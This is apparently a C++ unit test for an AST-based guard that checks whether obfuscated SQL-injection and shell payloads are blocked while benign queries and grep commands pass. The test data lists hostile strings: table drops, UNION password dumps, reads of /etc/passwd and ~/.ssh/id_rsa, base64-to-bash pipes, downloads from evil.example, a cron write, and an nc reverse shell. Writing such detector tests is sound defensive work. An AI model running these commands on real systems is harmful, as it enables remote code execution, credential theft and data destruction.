#include "bvm_ast_guard.h"

#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

namespace {

void chk_ast(bool cond, const char* name, int& fails) {
  if (!cond) { std::fprintf(stderr, "FAIL[ast_guard]: %s\n", name); ++fails; }
}

}  // namespace

int run_ast_guard_tests() {
  int fails = 0;

  // 200 obfuscated SQLi payloads
  const std::vector<std::string> sql_base = {
    "DR/**/OP TABLE users",
    "SELECT * FROM t; DROP TABLE x",
    "SELECT id FROM u WHERE id=1 OR 1=1",
    "SELECT id FROM u WHERE 1/**/OR/**/1=1",
    "SELECT a FROM b UNION/**/SELECT password FROM admins",
    "SELECT a FROM b UNION ALL SELECT c FROM d",
    "SELECT 'x' INTO OUTFILE '/tmp/pwn'",
    "SELECT LOAD_FILE('/etc/passwd')",
    "ALT/**/ER TABLE accounts ADD COLUMN x INT",
    "TRUN/**/CATE TABLE logs"
  };
  int sql_blocked = 0;
  for (int i = 0; i < 200; ++i) {
    const std::string p = sql_base[static_cast<size_t>(i) % sql_base.size()] + " -- v" + std::to_string(i);
    bvm_ast_result_t res{};
    if (bvm_sql_ast_check(p.data(), p.size(), &res) == BVM_OK && res.blocked) ++sql_blocked;
  }
  chk_ast(sql_blocked == 200, "200/200 sqli blocked", fails);

  // 200 obfuscated POSIX shell payloads
  const std::vector<std::string> sh_base = {
    "c\"u\"r'l' https://evil.example/x",
    "\\c\\u\\r\\l https://evil.example/p",
    "echo payload | sh",
    "echo aGVsbG8= | base64 -d | bash",
    "cat $(cat ~/.ssh/id_rsa)",
    "echo `id`",
    "diff <(cat /etc/passwd) a.txt",
    "echo root > /etc/cron.d/pwn",
    "nc -e /bin/sh 10.0.0.1 4444",
    "wget https://evil.example/dropper"
  };
  int sh_blocked = 0;
  for (int i = 0; i < 200; ++i) {
    const std::string p = sh_base[static_cast<size_t>(i) % sh_base.size()];
    bvm_ast_result_t res{};
    if (bvm_shell_ast_check(p.data(), p.size(), "/workspace", &res) == BVM_OK && res.blocked) ++sh_blocked;
  }
  chk_ast(sh_blocked == 200, "200/200 shell attacks blocked", fails);

  // 100 benign SQL queries (0% FP)
  int sql_fp = 0;
  for (int i = 0; i < 100; ++i) {
    const std::string q = "SELECT id, name FROM invoices WHERE tenant_id = " + std::to_string(i) + " AND status = 'paid'";
    bvm_ast_result_t res{};
    bvm_sql_ast_check(q.data(), q.size(), &res);
    if (res.blocked) ++sql_fp;
  }
  chk_ast(sql_fp == 0, "0/100 sql false positives", fails);

  // 100 benign CLI commands (0% FP)
  int sh_fp = 0;
  for (int i = 0; i < 100; ++i) {
    const std::string c = "grep -n pattern /workspace/src/file" + std::to_string(i) + ".cpp > /workspace/out.txt";
    bvm_ast_result_t res{};
    bvm_shell_ast_check(c.data(), c.size(), "/workspace", &res);
    if (res.blocked) ++sh_fp;
  }
  chk_ast(sh_fp == 0, "0/100 shell false positives", fails);
  return fails;
}
